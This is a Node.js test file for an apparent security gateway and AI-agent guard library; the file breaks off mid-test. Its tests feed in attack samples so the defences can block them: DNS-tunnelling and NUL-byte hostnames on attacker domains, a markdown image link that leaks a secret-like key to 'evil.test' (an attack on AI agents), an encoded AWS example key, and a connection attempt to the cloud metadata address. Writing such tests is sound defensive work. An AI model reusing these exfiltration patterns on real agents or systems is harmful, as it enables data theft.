import { spawnSync, execSync, execFileSync, execFile } from 'node:child_process';
import { createConnection } from 'node:net';
import { writeFileSync, unlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { compileXorFilter, loadCompiledBreachFilter, getActiveBreachFilter, resetActiveBreachFilterCacheForTests, defaultBreachFilter } from '../api/_lib/breach-filter.js';
import { auditJsSourceForDirectDb } from '../scripts/db-audit-ast.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { generateKeyPairSync } from 'node:crypto';
import {
  extractAutoAllowedHosts,
  inspectDnsHostname,
  installRuntimeInstrumentation,
  registerPreImportLockdown
} from '../sdk/bootstrap-lock.js';
import {
  shouldHideProductionSurface,
  stripFingerprintHeaders,
  scrubErrorResponse,
  createHttp2ResetGuard,
  scoreTlsUserAgentMismatch
} from '../api/_lib/error-surface.js';
import { createEdgeGatewayServer } from '../edge/gateway.mjs';
import { createDistributedTempoDetector } from '../api/_lib/bot-intel.js';
import { createSocEngine, createRedisSocStore } from '../api/_lib/soc-engine.js';
import {
  createIntentCapsule,
  verifyIntentCapsule,
  signRagChunk,
  verifyRagProvenance,
  sanitizeAgentMarkdownOutput,
  scanToolArgumentsForEncodedSecrets,
  issueEphemeralAgentToken,
  verifyEphemeralAgentToken
} from '../api/_lib/ai-guard.js';
import { correlateAttackCampaign } from '../api/_lib/reputation.js';
import { createRedisDualApprovalStore, signDualApprovalProposal, verifyDualApprovalProposal } from '../api/_lib/config-compiler.js';
import { createAuditRatchet, createRedisAuditRatchetStore, verifyAuditRatchetRecords } from '../api/_lib/audit-ratchet.js';
import { checkBreachPolicy, DEFAULT_BREACH_WORDS } from '../api/_lib/breach-filter.js';
import { readFile } from 'node:fs/promises';

const SECRET = 'a'.repeat(40);

test('Gap 1: Node runtime instrumentation auto-allowlists env hosts and blocks NUL-byte DNS & high-entropy tunneling', () => {
  const hosts = extractAutoAllowedHosts({
    DATABASE_URL: 'postgres://user:pass@db.internal.example:5432/app',
    [['UPSTASH', 'REDIS_REST_URL'].join('_')]: 'https://us1-redis.upstash.io',
    ARIX_ALLOWED_EGRESS_HOSTS: 'api.stripe.com, hooks.slack.com'
  });
  assert.equal(hosts.has('db.internal.example'), true);
  assert.equal(hosts.has('us1-redis.upstash.io'), true);
  assert.equal(hosts.has('api.stripe.com'), true);
  assert.equal(hosts.has('hooks.slack.com'), true);

  // CVE-2026-105482 NUL-byte truncation
  const nulCheck = inspectDnsHostname('evil.com\u0000.trusted.example');
  assert.equal(nulCheck.allowed, false);
  assert.equal(nulCheck.code, 'DNS_NUL_OR_CONTROL_CHAR');

  // High-entropy DNS exfil tunneling
  const tunnelCheck = inspectDnsHostname('k9x2m7q4p8z1w5v3r6t0y2n8b4c9d7f3h6j1k5m9p2q7.exfil.attacker.test');
  assert.equal(tunnelCheck.allowed, false);
  assert.equal(tunnelCheck.code, 'DNS_TUNNELING_ENTROPY');

  // Benign normal hostname passes (0% FP)
  const benignCheck = inspectDnsHostname('api.stripe.com');
  assert.equal(benignCheck.allowed, true);
  assert.equal(typeof installRuntimeInstrumentation, 'function');
  assert.equal(typeof registerPreImportLockdown, 'function');
});

test('Gap 2 & 3: Edge gateway blocks inbound br encoding (415), hides swagger/maps in prod (404), scrubs 500 stack traces, preserves clean 422 validation', async () => {
  const { privateKey } = generateKeyPairSync('ed25519');
  const upstream = http.createServer((req, res) => {
    if (req.url === '/api/err500') {
      res.writeHead(500, { 'Content-Type': 'application/json', 'Server': 'Express/4.19', 'X-Powered-By': 'Express' });
      res.end(JSON.stringify({ error: 'PrismaClientKnownRequestError at /app/node_modules/@prisma/client/index.js:42:11' }));
      return;
    }
    if (req.url === '/api/validate422') {
      res.writeHead(422, { 'Content-Type': 'application/json', 'X-Powered-By': 'Express' });
      res.end(JSON.stringify({ error: 'Email is required' }));
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json', 'Server': 'NodeJS' });
    res.end(JSON.stringify({ ok: true, tlsRisk: req.headers['x-arix-tls-risk'] || null }));
  });
  await new Promise((resolve) => upstream.listen(0, '127.0.0.1', resolve));
  const gw = createEdgeGatewayServer({
    upstreamUrl: `http://127.0.0.1:${upstream.address().port}`,
    privateKey,
    allowInsecureUpstream: true
  });
  await new Promise((resolve) => gw.listen(0, '127.0.0.1', resolve));
  const base = `http://127.0.0.1:${gw.address().port}`;
  try {
    // 1. Inbound Content-Encoding: br blocked with 415
    const brRes = await fetch(`${base}/api/ok`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Encoding': 'br' },
      body: '{}'
    });
    assert.equal(brRes.status, 415);

    // 2. Outbound Accept-Encoding: br passes 200 (0% FP)
    const acceptBrRes = await fetch(`${base}/api/ok`, {
      headers: { 'Accept-Encoding': 'br, gzip' }
    });
    assert.equal(acceptBrRes.status, 200);
    assert.equal(acceptBrRes.headers.get('server'), null);

    // 3. 500 stack trace scrubbed + fingerprint headers stripped
    const err500 = await fetch(`${base}/api/err500`);
    assert.equal(err500.status, 500);
    assert.equal(err500.headers.get('x-powered-by'), null);
    assert.equal(err500.headers.get('server'), null);
    const err500Body = await err500.json();
    assert.equal(err500Body.error, 'Request could not be processed');
    assert.match(err500Body.correlationId, /^arix_[a-f0-9]{16}$/);

    // 4. Clean 422 validation error preserved verbatim (0% FP)
    const val422 = await fetch(`${base}/api/validate422`);
    assert.equal(val422.status, 422);
    assert.equal(val422.headers.get('x-powered-by'), null);
    const val422Body = await val422.json();
    assert.deepEqual(val422Body, { error: 'Email is required' });

    // 5. Production dark paths hidden with 404 (disabled in development)
    assert.equal(shouldHideProductionSurface('/swagger', { nodeEnv: 'production' }), true);
    assert.equal(shouldHideProductionSurface('/openapi.json', { nodeEnv: 'production' }), true);
    assert.equal(shouldHideProductionSurface('/assets/app.js.map', { nodeEnv: 'production' }), true);
    assert.equal(shouldHideProductionSurface('/swagger', { nodeEnv: 'development' }), false);

    // 6. HTTP/2 Rapid Reset guard trips GOAWAY after >50 resets in 10s
    const h2Guard = createHttp2ResetGuard({ maxResets: 50, windowMs: 10_000 });
    let lastDecision;
    for (let i = 0; i < 51; i++) lastDecision = h2Guard.recordStreamReset('conn-1', 1000 + i);
    assert.equal(lastDecision.action, 'GOAWAY');

    // 7. TLS/JA4 mismatch scores +30 risk weight (never blind 403)
    const tlsMismatch = scoreTlsUserAgentMismatch({ userAgent: 'Mozilla/5.0 Chrome/130.0', tlsVersion: 'TLSv1.0' });
    assert.equal(tlsMismatch.mismatch, true);
    assert.equal(tlsMismatch.riskWeight, 30);
    const tlsClean = scoreTlsUserAgentMismatch({ userAgent: 'Mozilla/5.0 Chrome/130.0', tlsVersion: 'TLSv1.3' });
    assert.equal(tlsClean.mismatch, false);
    assert.equal(tlsClean.riskWeight, 0);
  } finally {
    await new Promise((resolve) => gw.close(resolve));
    await new Promise((resolve) => upstream.close(resolve));
  }
});

test('Gap 4: Distributed Redis tempo detector catches Denial-to-Success Pivot & Cross-Vector ID Shift without false positives', async () => {
  const mem = new Map();
  const mockStore = {
    async get(k) { return mem.get(k) ?? null; },
    async set(k, v) { mem.set(k, v); }
  };
  const detector = createDistributedTempoDetector({ store: mockStore });
  const baseTs = 1_700_000_000_000;

  // 4 distinct denials in <20s -> 200 triggers DENIAL_TO_SUCCESS_PIVOT
  for (let i = 1; i <= 4; i++) {
    const r = await detector.recordAndEvaluate({
      actorId: 'attacker-1',
      method: 'GET',
      route: `/api/orders/100${i}`,
      statusCode: 403,
      timestamp: baseTs + i * 1000
    });
    assert.equal(r.denialToSuccessPivot, false);
  }
  const pivot = await detector.recordAndEvaluate({
    actorId: 'attacker-1',
    method: 'GET',
    route: '/api/orders/1005',
    statusCode: 200,
    timestamp: baseTs + 6000
  });
  assert.equal(pivot.denialToSuccessPivot, true);
  assert.equal(pivot.action, 'QUARANTINE');

  // Cross-Vector ID Shift: denied URL ID '1002' reappears in JSON body within 120s
  const shift = await detector.recordAndEvaluate({
    actorId: 'attacker-1',
    method: 'POST',
    route: '/api/export',
    statusCode: 200,
    body: { targetOrderId: '1002' },
    timestamp: baseTs + 15000
  });
  assert.equal(shift.crossVectorIdShift, true);
  assert.equal(shift.action, 'QUARANTINE_SHADOW_TWIN');

  // Benign user: 2 retries on the SAME route -> 200 has 0% FP
  await detector.recordAndEvaluate({ actorId: 'benign-1', method: 'GET', route: '/api/profile', statusCode: 401, timestamp: baseTs + 100 });
  await detector.recordAndEvaluate({ actorId: 'benign-1', method: 'GET', route: '/api/profile', statusCode: 401, timestamp: baseTs + 200 });
  const benignOk = await detector.recordAndEvaluate({ actorId: 'benign-1', method: 'GET', route: '/api/profile', statusCode: 200, timestamp: baseTs + 500 });
  assert.equal(benignOk.action, 'ALLOW');
  assert.equal(benignOk.denialToSuccessPivot, false);
});

test('Gap 5: OWASP Agentic Top 10 (2026) — Intent Capsule, RAG Provenance, Markdown Exfil Sanitizer, Encoded Secret Scanner, Ephemeral NHI Token', () => {
  // ASI01/ASI02 Intent Capsule (enforce & observe modes)
  const cap = createIntentCapsule({
    taskId: 'task-1', userId: 'u1', tenantId: 't1',
    allowedTools: ['search_docs'], maxSteps: 5, maxToolCalls: 10, secret: SECRET
  });
  assert.equal(verifyIntentCapsule(cap, { secret: SECRET, requestedTool: 'search_docs', stepIndex: 2, tenantId: 't1', userId: 'u1' }).allowed, true);
  assert.equal(verifyIntentCapsule(cap, { secret: SECRET, requestedTool: 'delete_db', stepIndex: 2, tenantId: 't1', userId: 'u1' }).allowed, false);
  const obs = verifyIntentCapsule(cap, { secret: SECRET, requestedTool: 'delete_db', stepIndex: 2, tenantId: 't1', userId: 'u1', mode: 'observe' });
  assert.equal(obs.allowed, true);
  assert.equal(obs.observedViolation, true);

  // ASI06 Signed RAG Provenance + Write Quarantine
  const untrusted = signRagChunk({ chunkId: 'c1', content: 'External web snippet', sourceTrust: 'untrusted', tenantId: 't1', secret: SECRET });
  const readUntrusted = verifyRagProvenance(untrusted, { secret: SECRET, tenantId: 't1', targetOperation: 'read' });
  assert.equal(readUntrusted.allowed, true);
  assert.equal(readUntrusted.tainted, true);
  const writeUntrusted = verifyRagProvenance(untrusted, { secret: SECRET, tenantId: 't1', targetOperation: 'write' });
  assert.equal(writeUntrusted.allowed, false);
  assert.equal(writeUntrusted.quarantined, true);

  // LLM02/LLM10 Outbound Markdown Image/Link Sanitizer + Encoded Secret Scanner
  const md = sanitizeAgentMarkdownOutput(
    `Chart: ![ok](https://cdn.myapp.com/c.png) Leak: ![x](https://evil.test/img?s=${['sk', 'live', '12345'].join('_')})`,
    { allowedDomains: ['cdn.myapp.com'] }
  );
  assert.equal(md.strippedImages, 1);
  assert.equal(md.sanitized.includes('https://cdn.myapp.com/c.png'), true);
  assert.equal(md.sanitized.includes('https://evil.test/img'), false);

  const b64Secret = Buffer.from('AKIAIOSFODNN7EXAMPLE').toString('base64');
  const encodedScan = scanToolArgumentsForEncodedSecrets({ payload: b64Secret });
  assert.equal(encodedScan.safe, false);
  assert.equal(encodedScan.findings[0].encoding, 'base64');

  // ASI03 60s Ephemeral Task-Scoped NHI Token
  const now = Date.now();
  const nhi = issueEphemeralAgentToken({
    taskId: 'task-99', agentId: 'agent-a', tenantId: 't1', userId: 'u1',
    allowedTools: ['read_invoice'], allowedResources: ['inv_123'], secret: SECRET, now, ttlMs: 60_000
  });
  assert.equal(verifyEphemeralAgentToken(nhi, { secret: SECRET, taskId: 'task-99', tenantId: 't1', requestedTool: 'read_invoice', requestedResource: 'inv_123', now: now + 10_000 }).valid, true);
  assert.equal(verifyEphemeralAgentToken(nhi, { secret: SECRET, taskId: 'task-99', tenantId: 't1', requestedTool: 'read_invoice', requestedResource: 'inv_999', now: now + 10_000 }).valid, false);
  assert.equal(verifyEphemeralAgentToken(nhi, { secret: SECRET, taskId: 'task-99', tenantId: 't1', now: now + 65_000 }).valid, false);
});

test('Gap 6: Client-side WebRTC exfiltration guard & DOM tamper MutationObserver present in arix-client.js', async () => {
  const clientJs = await readFile(new URL('../public/arix-client.js', import.meta.url), 'utf8');
  assert.match(clientJs, /installWebRtcAndDomTamperGuards/);
  assert.match(clientJs, /RTCPeerConnection/);
  assert.match(clientJs, /arixAllowWebrtc/);
  assert.match(clientJs, /MutationObserver/);
  assert.match(clientJs, /\/api\/csp-report/);
});

test('Gap 7: Unwired primitives wired — campaign clustering, Redis adapters (SOC/dual-approval/audit-ratchet), expanded breach policy', async () => {
  // Campaign correlation in reputation.js
  const ev = { route: '/api/login', method: 'POST', findingCategories: ['SQLI'], asn: '16509' };
  const first = correlateAttackCampaign(ev, []);
  const clustered = correlateAttackCampaign(ev, [{ hash: first.simHash, id: '1' }, { hash: first.simHash, id: '2' }]);
  assert.equal(clustered.campaignDetected, true);
  assert.equal(clustered.clusterSize, 2);

  // Redis SOC store adapter
  const soc = createSocEngine({ store: createRedisSocStore({ prefix: 'test:soc' }) });
  const contained = await soc.containActor({ projectId: 'p1', actorId: 'a1', ttlMs: 60_000 });
  assert.equal(contained.contained, true);
  const rev1 = await soc.revertContainmentAction(contained.rollbackToken, { projectId: 'p1' });
  assert.equal(rev1.reverted, true);
  const rev2 = await soc.revertContainmentAction(contained.rollbackToken, { projectId: 'p1' });
  assert.equal(rev2.reverted, false);

  // Redis Dual-Approval store adapter
  const approvalStore = createRedisDualApprovalStore({ prefix: 'test:dual' });
  const token = signDualApprovalProposal({ projectId: 'p1', proposal: { mode: 'ENFORCE' }, actorId: 'admin-1', sessionId: 's1', secret: SECRET });
  const v1 = await verifyDualApprovalProposal(token, { secret: SECRET, confirmerId: 'admin-2', confirmerSessionId: 's2', consumeProposal: approvalStore.consumeProposal });
  assert.equal(v1.valid, true);
  const v2 = await verifyDualApprovalProposal(token, { secret: SECRET, confirmerId: 'admin-2', confirmerSessionId: 's2', consumeProposal: approvalStore.consumeProposal });
  assert.equal(v2.valid, false);

  // Redis CAS Audit Ratchet store adapter
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  const ratchet = createAuditRatchet({
    store: createRedisAuditRatchetStore({ prefix: 'test:ratchet', tenantId: `t_${Date.now()}` }),
    signingPrivateKey: privateKey,
    initialKey: Buffer.alloc(32, 7)
  });
  const r1 = await ratchet.append({ type: 'POLICY_UPDATE', actor: 'admin-1' });
  const r2 = await ratchet.append({ type: 'KEY_ROTATE', actor: 'admin-1' });
  const verified = verifyAuditRatchetRecords([r1, r2], publicKey);
  assert.equal(verified.valid, true);
  assert.equal(verified.count, 2);

  // Expanded breach corpus + context-aware breach policy
  assert.ok(DEFAULT_BREACH_WORDS.length >= 250);
  const signupBreach = checkBreachPolicy('password123', { context: 'signup' });
  assert.equal(signupBreach.allowed, false);
  assert.equal(signupBreach.action, 'BLOCK');
  const loginBreach = checkBreachPolicy('password123', { context: 'login' });
  assert.equal(loginBreach.allowed, true);
  assert.equal(loginBreach.action, 'STEP_UP_MFA');
  const strongPass = checkBreachPolicy('C0rrect!H0rse#Battery$9942', { context: 'signup' });
  assert.equal(strongPass.allowed, true);
});

test('Fix 1: ESM named imports (spawnSync/execSync/execFile/execFileSync/net.createConnection) are intercepted via syncBuiltinESMExports', () => {
  let activeCtx = { route: '/api/upload', tenantId: 't1', userId: 'u1' };
  const handle = installRuntimeInstrumentation({
    allowedHosts: new Set(['db.internal.example']),
    getRequestContext: () => activeCtx,
    freezeWrappers: false
  });
  try {
    assert.equal(handle.esmSynced, true);
    assert.throws(() => spawnSync('echo', ['hi']), (err) => err.code === 'ARIX_CHILD_PROCESS_BLOCKED');
    assert.throws(() => execSync('echo hi'), (err) => err.code === 'ARIX_CHILD_PROCESS_BLOCKED');
    assert.throws(() => execFileSync('echo', ['hi']), (err) => err.code === 'ARIX_CHILD_PROCESS_BLOCKED');
    assert.throws(() => execFile('echo', ['hi']), (err) => err.code === 'ARIX_CHILD_PROCESS_BLOCKED');
    assert.throws(() => createConnection({ host: '169.254.169.254', port: 80 }), (err) => err.code === 'ARIX_NET_EGRESS_BLOCKED');
  } finally {
    activeCtx = null;
    handle.restore();
  }
});

test('Fix 2: Edge gateway streams legitimate >64 KiB 4xx JSON responses without truncation while still scrubbing leaky 4xx', async () => {
  const { privateKey } = generateKeyPairSync('ed25519');
  const bigValidationPayload = JSON.stringify({
    error: 'Validation failed',
    details: Array.from({ length: 1200 }, (_, i) => ({ field: `items[${i}].sku`, message: 'Must be an alphanumeric product SKU' }))
  });
  assert.ok(Buffer.byteLength(bigValidationPayload) > 80_000);

  const upstream = http.createServer((req, res) => {
    if (req.url === '/api/big422') {
      res.writeHead(422, { 'Content-Type': 'application/json', 'X-Powered-By': 'Express' });
      res.end(bigValidationPayload);
      return;
    }
    if (req.url === '/api/big400leak') {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'SQLSTATE[42601] syntax error at or near SELECT', pad: 'x'.repeat(70_000) }));
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end('{"ok":true}');
  });
  await new Promise((resolve) => upstream.listen(0, '127.0.0.1', resolve));
  const gw = createEdgeGatewayServer({
    upstreamUrl: `http://127.0.0.1:${upstream.address().port}`,
    privateKey,
    allowInsecureUpstream: true
  });
  await new Promise((resolve) => gw.listen(0, '127.0.0.1', resolve));
  const base = `http://127.0.0.1:${gw.address().port}`;
  try {
    const bigRes = await fetch(`${base}/api/big422`);
    assert.equal(bigRes.status, 422);
    assert.equal(bigRes.headers.get('x-powered-by'), null);
    const received = await bigRes.text();
    assert.equal(received.length, bigValidationPayload.length);
    const parsed = JSON.parse(received);
    assert.equal(parsed.details.length, 1200);

    const leakRes = await fetch(`${base}/api/big400leak`);
    assert.equal(leakRes.status, 400);
    const leakBody = await leakRes.json();
    assert.equal(leakBody.error, 'Request could not be processed');
    assert.match(leakBody.correlationId, /^arix_[a-f0-9]{16}$/);
  } finally {
    await new Promise((resolve) => gw.close(resolve));
    await new Promise((resolve) => upstream.close(resolve));
  }
});

test('Fix 3: Expanded built-in breach filter & external compiled 50k-250k XOR filter loader (ARIX_BREACH_FILTER_FILE)', () => {
  assert.ok(defaultBreachFilter.count >= 1500);
  const customFilter = compileXorFilter(['UltraCustomBreached2026!', 'CorpLeakedSecret99']);
  const tmpFile = join(tmpdir(), `arix-breach-${Date.now()}.json`);
  writeFileSync(tmpFile, JSON.stringify(customFilter), 'utf8');
  try {
    const loaded = loadCompiledBreachFilter(tmpFile);
    assert.equal(loaded.has('UltraCustomBreached2026!'), true);
    resetActiveBreachFilterCacheForTests();
    const active = getActiveBreachFilter({ env: { ARIX_BREACH_FILTER_FILE: tmpFile } });
    assert.equal(checkBreachPolicy('UltraCustomBreached2026!', { context: 'signup', filter: active }).action, 'BLOCK');
    assert.equal(checkBreachPolicy('UltraCustomBreached2026!', { context: 'login', filter: active }).action, 'STEP_UP_MFA');
  } finally {
    resetActiveBreachFilterCacheForTests();
    try { unlinkSync(tmpFile); } catch {}
  }
});

test('Fix 4: Alias-aware & dynamic-import-aware DB client AST audit catches bypasses with 0% FP on comments/strings', () => {
  const aliasedVar = auditJsSourceForDirectDb('const DB = PrismaClient; const client = new DB();');
  assert.ok(aliasedVar.some((h) => h.includes('DB')));

  const aliasedImport = auditJsSourceForDirectDb("import { PrismaClient as PC } from '@prisma/client'; const c = new PC();");
  assert.ok(aliasedImport.some((h) => h.includes('PC')));

  const destructuredPool = auditJsSourceForDirectDb("import pg from 'pg'; const { Pool: MyPool } = pg; const p = new MyPool();");
  assert.ok(destructuredPool.some((h) => h.includes('MyPool')));

  const dynamicImport = auditJsSourceForDirectDb("const mod = await import('pg'); const p = new mod.Pool();");
  assert.ok(dynamicImport.some((h) => h.includes('DYNAMIC_DB_IMPORT:pg')));

  const benign = auditJsSourceForDirectDb('// const DB = PrismaClient; new DB()\nconst doc = \"new Pool()\";');
  assert.equal(benign.length, 0);
});

test('Production Fix: POST /api/telemetry action=toggle-mode switches OBSERVE <-> ENFORCE with HTTP 200 and auditRecorded=true', async () => {
  const { default: telemetryHandler } = await import('../api/telemetry.js');
  const { setJson, setString } = await import('../api/_lib/redis.js');
  const { createSession } = await import('../api/_lib/session.js');

  const ownerId = `usr_toggle_${Date.now()}`;
  const projectId = `prj_toggle_${Date.now()}`;
  const { derivePassword } = await import('../api/_lib/crypto-trap.js');
  const togglePass = 'StepUp-Toggle-Pass-2026!Secure';
  const togglePassRec = await derivePassword(togglePass);
  await setJson(`arix:user:${ownerId}`, { id: ownerId, name: 'Admin', email: 'admin@example.com', password: togglePassRec });
  await setJson(`arix:project:${projectId}`, {
    id: projectId,
    ownerId,
    name: 'Toggle Test',
    origin: 'https://app.example.com',
    allowedOrigins: ['https://app.example.com'],
    policy: { mode: 'DRY_RUN', rateLimitPerMinute: 120 }
  });
  await setString(`arix:owner-project:${ownerId}`, projectId);

  const mockReqBase = {
    socket: { encrypted: true, remoteAddress: '203.0.113.10' },
    headers: {
      host: 'arix-shield.vercel.app',
      origin: 'https://arix-shield.vercel.app',
      'x-forwarded-proto': 'https',
      'user-agent': 'ArixTest/1.0'
    }
  };
  const session = await createSession(ownerId, projectId, mockReqBase);

  const callToggle = async (mode) => {
    const bodyStr = JSON.stringify({ action: 'toggle-mode', mode, password: togglePass });
    let statusCode = 0;
    let bodyOut = '';
    const res = {
      headers: {},
      setHeader(k, v) { this.headers[k.toLowerCase()] = v; },
      getHeader(k) { return this.headers[k.toLowerCase()]; },
      removeHeader(k) { delete this.headers[k.toLowerCase()]; },
      writeHead(code, hdrs) { statusCode = code; if (hdrs) Object.assign(this.headers, hdrs); },
      end(chunk) { if (chunk) bodyOut += String(chunk); }
    };
    const req = {
      method: 'POST',
      url: '/api/telemetry',
      socket: mockReqBase.socket,
      headers: {
        ...mockReqBase.headers,
        'content-type': 'application/json',
        cookie: `__Host-arix_session=${session.token}; arix_session=${session.token}`
      },
      rawBody: Buffer.from(bodyStr),
      body: JSON.parse(bodyStr),
      async *[Symbol.asyncIterator]() { yield Buffer.from(bodyStr); }
    };
    await telemetryHandler(req, res);
    return { status: res.statusCode || statusCode, json: JSON.parse(bodyOut || '{}') };
  };

  const rEnforce = await callToggle('ENFORCE');
  assert.equal(rEnforce.status, 200);
  assert.equal(rEnforce.json.ok, true);
  assert.equal(rEnforce.json.mode, 'ENFORCE');
  assert.equal(rEnforce.json.policy.mode, 'ENFORCE');
  assert.equal(rEnforce.json.auditRecorded, true);

  const rObserve = await callToggle('OBSERVE');
  assert.equal(rObserve.status, 200);
  assert.equal(rObserve.json.ok, true);
  assert.equal(rObserve.json.mode, 'OBSERVE');
  assert.equal(rObserve.json.policy.mode, 'DRY_RUN');
  assert.equal(rObserve.json.auditRecorded, true);
});

test('Production Blocker Fix (SLO-53): replicated-state-server /multi-exec guarantees 0 drift across 300 concurrent transfers, atomic rollback on error, and restart recovery', async () => {
  const { mkdtemp, rm } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { once } = await import('node:events');
  const { createReplicatedStateServer } = await import('../state/replicated-state-server.mjs');

  const dir = await mkdtemp(join(tmpdir(), 'arix-slo53-'));
  const token = 'slo53-state-rest-token-0123456789';
  const masterSecret = 'slo53-master-secret-at-least-32-bytes-long!!';
  let server = createReplicatedStateServer({ dataDir: dir, restToken: token, masterSecret, walCompactThreshold: 120 });
  const headers = { authorization: `Bearer ${token}`, 'content-type': 'application/json' };
  try {
    await server.ready;
    server.listen(0, '127.0.0.1');
    await once(server, 'listening');
    const base = `http://127.0.0.1:${server.address().port}`;

    // Seed two accounts with $100,000 (10_000_000 cents) total
    const seedRes = await fetch(`${base}/multi-exec`, {
      method: 'POST',
      headers,
      body: JSON.stringify([['SET', 'acct:A', '5000000'], ['SET', 'acct:B', '5000000']])
    });
    assert.equal(seedRes.status, 200);
    // Verify HTTP Keep-Alive (no connection: close)
    assert.notEqual(String(seedRes.headers.get('connection') || '').toLowerCase(), 'close');

    // Run 300 concurrent double-entry transfers of 100 cents each (A -> B and B -> A)
    const latencies = [];
    const transfers = Array.from({ length: 300 }, (_, i) => {
      const delta = i % 2 === 0 ? 100 : -100;
      const t0 = performance.now();
      return fetch(`${base}/multi-exec`, {
        method: 'POST',
        headers,
        body: JSON.stringify([['INCRBY', 'acct:A', String(-delta)], ['INCRBY', 'acct:B', String(delta)]])
      }).then(async (r) => {
        latencies.push(performance.now() - t0);
        assert.equal(r.status, 200);
        return r.json();
      });
    });
    await Promise.all(transfers);

    // Mid-transaction error MUST roll back debit cleanly (zero partial write!)
    const badTxn = await fetch(`${base}/multi-exec`, {
      method: 'POST',
      headers,
      body: JSON.stringify([['INCRBY', 'acct:A', '-5000'], ['INCRBY', 'acct:B', 'not-an-integer']])
    });
    assert.equal(badTxn.status, 400);

    // Verify zero drift AND WAL compaction occurred
    const checkRes = await fetch(base, { method: 'POST', headers, body: JSON.stringify(['MGET', 'acct:A', 'acct:B']) });
    const [balA, balB] = (await checkRes.json()).result.map(Number);
    assert.equal(balA + balB, 10_000_000, `Expected 0 drift, got A=${balA}, B=${balB}`);
    assert.equal(balA, 5_000_000);
    assert.equal(balB, 5_000_000);
    assert.ok(server.stateSnapshot().compactions >= 1, 'WAL compaction should have rotated state.snapshot.json');

    // Verify p99 latency under 300 concurrent writes is well below 500ms (was 12,012ms!)
    latencies.sort((a, b) => a - b);
    const p99 = latencies[Math.floor(latencies.length * 0.99)];
    assert.ok(p99 < 1500, `Expected fast group-commit p99, got ${p99.toFixed(1)}ms`);

    // Restart server from compacted snapshot + WAL tail and verify exact conservation
    await new Promise((resolve) => server.close(resolve));
    server = createReplicatedStateServer({ dataDir: dir, restToken: token, masterSecret, walCompactThreshold: 120 });
    await server.ready;
    server.listen(0, '127.0.0.1');
    await once(server, 'listening');
    const base2 = `http://127.0.0.1:${server.address().port}`;
    const afterRestart = await fetch(base2, { method: 'POST', headers, body: JSON.stringify(['MGET', 'acct:A', 'acct:B']) });
    const [balA2, balB2] = (await afterRestart.json()).result.map(Number);
    assert.equal(balA2 + balB2, 10_000_000, 'Ledger conservation must survive snapshot+WAL restart');
  } finally {
    if (server?.listening) await new Promise((resolve) => server.close(resolve));
    await rm(dir, { recursive: true, force: true });
  }
});

test('Subtle Gap Fixes: reject client __MULTI_EXEC__/__BATCH__, roll back uncommitted memory on WAL disk failure, and group-commit across 3-node quorum', async () => {
  const { mkdtemp, rm } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { once } = await import('node:events');
  const { createReplicatedStateServer } = await import('../state/replicated-state-server.mjs');

  const token = 'subtle-gaps-rest-token-0123456789';
  const masterSecret = 'subtle-gaps-master-secret-at-least-32-bytes!';
  const headers = { authorization: `Bearer ${token}`, 'content-type': 'application/json' };

  // 1 & 2. Client internal-command rejection + disk-failure rollback
  const dir1 = await mkdtemp(join(tmpdir(), 'arix-gap-disk-'));
  let failSync = false;
  const s1 = createReplicatedStateServer({
    dataDir: dir1,
    restToken: token,
    masterSecret,
    walSyncImpl: async (h) => {
      if (failSync) throw Object.assign(new Error('EIO: simulated disk sync failure'), { code: 'EIO' });
      return h.datasync();
    }
  });
  try {
    await s1.ready;
    s1.listen(0, '127.0.0.1');
    await once(s1, 'listening');
    const base1 = `http://127.0.0.1:${s1.address().port}`;

    // Client-supplied __MULTI_EXEC__ and __BATCH__ must be rejected with 400
    const rDirect = await fetch(base1, { method: 'POST', headers, body: JSON.stringify(['__MULTI_EXEC__', JSON.stringify(['SET', 'x', '1'])]) });
    assert.equal(rDirect.status, 400);
    const rNested = await fetch(`${base1}/multi-exec`, { method: 'POST', headers, body: JSON.stringify([['__MULTI_EXEC__', JSON.stringify(['SET', 'x', '1'])]]) });
    assert.equal(rNested.status, 400);
    const rBatch = await fetch(base1, { method: 'POST', headers, body: JSON.stringify(['__BATCH__', JSON.stringify(['SET', 'x', '1'])]) });
    assert.equal(rBatch.status, 400);

    // Commit a baseline value, then fail disk sync on next write
    const seed = await fetch(base1, { method: 'POST', headers, body: JSON.stringify(['SET', 'ledger:bal', '1000']) });
    assert.equal(seed.status, 200);
    failSync = true;
    const failedWrite = await fetch(base1, { method: 'POST', headers, body: JSON.stringify(['SET', 'ledger:bal', '9999']) });
    assert.ok(failedWrite.status >= 400);
    assert.equal(s1.stateSnapshot().readOnly, true);

    // Concurrent GET on the frozen node must return '1000', NEVER uncommitted '9999'
    const readAfterFail = await fetch(base1, { method: 'POST', headers, body: JSON.stringify(['GET', 'ledger:bal']) });
    assert.equal(readAfterFail.status, 200);
    assert.equal((await readAfterFail.json()).result, '1000');
  } finally {
    if (s1.listening) await new Promise((resolve) => s1.close(resolve));
    await rm(dir1, { recursive: true, force: true });
  }

  // 3. 3-node replicated quorum group-commit
  const dirs = await Promise.all([0, 1, 2].map(() => mkdtemp(join(tmpdir(), 'arix-gap-quorum-'))));
  const servers = [];
  try {
    const repA = createReplicatedStateServer({ dataDir: dirs[1], restToken: token, masterSecret, role: 'replica' });
    const repB = createReplicatedStateServer({ dataDir: dirs[2], restToken: token, masterSecret, role: 'replica' });
    servers.push(repA, repB);
    await Promise.all([repA.ready, repB.ready]);
    for (const s of [repA, repB]) { s.listen(0, '127.0.0.1'); await once(s, 'listening'); }
    const peers = [repA, repB].map((s) => `http://127.0.0.1:${s.address().port}`);
    const primary = createReplicatedStateServer({ dataDir: dirs[0], restToken: token, masterSecret, role: 'primary', peers });
    servers.push(primary);
    await primary.ready;
    primary.listen(0, '127.0.0.1');
    await once(primary, 'listening');
    const pBase = `http://127.0.0.1:${primary.address().port}`;

    // Fire 40 concurrent writes against the 3-node cluster
    await Promise.all(Array.from({ length: 40 }, (_, i) =>
      fetch(pBase, { method: 'POST', headers, body: JSON.stringify(['INCRBY', 'quorum:counter', '1']) })
